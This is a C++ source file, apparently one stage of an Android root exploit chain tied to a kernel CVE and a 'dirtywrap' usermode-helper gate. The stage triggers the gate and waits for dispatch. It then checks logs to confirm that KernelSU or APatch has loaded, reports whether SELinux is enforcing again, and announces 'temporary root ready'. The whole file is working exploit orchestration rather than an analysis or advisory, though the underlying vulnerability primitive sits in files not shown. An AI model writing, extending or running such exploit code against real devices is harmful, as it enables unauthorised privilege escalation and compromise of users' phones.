#include "session/root_child_frontend.hpp"

#include "kernelsnitch/utils.h"
#include "session/backend/cve_2026_145930/umh_gate.hpp"
#include "session/exploit_session.hpp"
#include "session/handoff_probe.hpp"
#include "support/run_state.hpp"

namespace lsprivilege::session::frontend {
    namespace {
        constexpr std::uint32_t kUmhForwardDispatchedTimeoutMs = 5000;
    }

    StageResult UmhForwardPolicy::run(ExploitSession &session,
                                      const VictimChain &chain) {
        support::run_state::enter("handoff");
        (void) chain;
        using backend::dirtywrap::UmhGateError;

        if (!session.umh_gate.has_value() ||
            !session.umh_gate->setup_complete()) {
            pr_warning("umh_forward: missing dirtywrap gate state\n");
            session.umh_gate.reset();
            return StageResult::Failed;
        }
        backend::dirtywrap::UmhGate &gate = *session.umh_gate;

        auto fail_and_release = [&](const char *message,
                                    UmhGateError status) -> StageResult {
            pr_warning("%s (error=%u)\n", message,
                       static_cast<unsigned int>(status));
            const UmhGateError cancel_status = gate.cancel();
            if (cancel_status != UmhGateError::Ok) {
                pr_warning("umh_forward: gate cancel failed (error=%u)\n",
                           static_cast<unsigned int>(cancel_status));
            }
            const UmhGateError cleanup_status = gate.cleanup();
            if (cleanup_status != UmhGateError::Ok) {
                pr_warning("umh_forward: gate cleanup failed (error=%u)\n",
                           static_cast<unsigned int>(cleanup_status));
            }
            session.umh_gate.reset();
            return StageResult::Failed;
        };

        const UmhGateError signal_status = gate.signal_go();
        if (signal_status != UmhGateError::Ok) {
            return fail_and_release("umh_forward: failed to signal go",
                                    signal_status);
        }
        const UmhGateError dispatched_status =
                gate.wait_dispatched(kUmhForwardDispatchedTimeoutMs);
        if (dispatched_status != UmhGateError::Ok) {
            return fail_and_release(
                    "umh_forward: forwarder did not consume go in time",
                    dispatched_status);
        }

        HandoffPollPolicy handoff_policy;
        handoff_policy.module_poll_attempts =
                session.profile.handoff_module_poll_attempts();
        handoff_policy.module_poll_interval_ms =
                session.profile.handoff_module_poll_interval_ms();
        handoff_policy.enforce_poll_attempts =
                session.profile.handoff_enforce_poll_attempts();
        handoff_policy.enforce_poll_interval_ms =
                session.profile.handoff_enforce_poll_interval_ms();
        const HandoffProbeResult handoff_result =
                handoff_probe_run(handoff_policy, session.runtime.ksu_log_path);
        if (handoff_result.enforce_ok)
            pr_info("enforce=1 (enforcing)\n");
        else if (handoff_result.ksu_log_loaded)
            pr_warning("enforce=0 (still permissive)\n");
        const int32_t kernelsu_ready = handoff_result.ready() ? 1 : 0;

        const char *mgr_name =
                (session.runtime.is_apatch() || handoff_result.is_apatch)
                    ? "APatch"
                    : "KernelSU";
        if (kernelsu_ready)
            pr_success("%s ready\n", mgr_name);
        else if (handoff_result.ksu_log_failed)
            pr_warning("%s module load failed\n", mgr_name);
        else
            pr_warning("temporary root ready; %s module load pending\n",
                       mgr_name);

        const UmhGateError cleanup_status = gate.cleanup();
        if (cleanup_status != UmhGateError::Ok) {
            pr_warning("umh_forward: gate cleanup failed (error=%u)\n",
                       static_cast<unsigned int>(cleanup_status));
        }
        session.umh_gate.reset();
        support::run_state::complete("handoff");
        return StageResult::Done;
    }
} // namespace lsprivilege::session::frontend
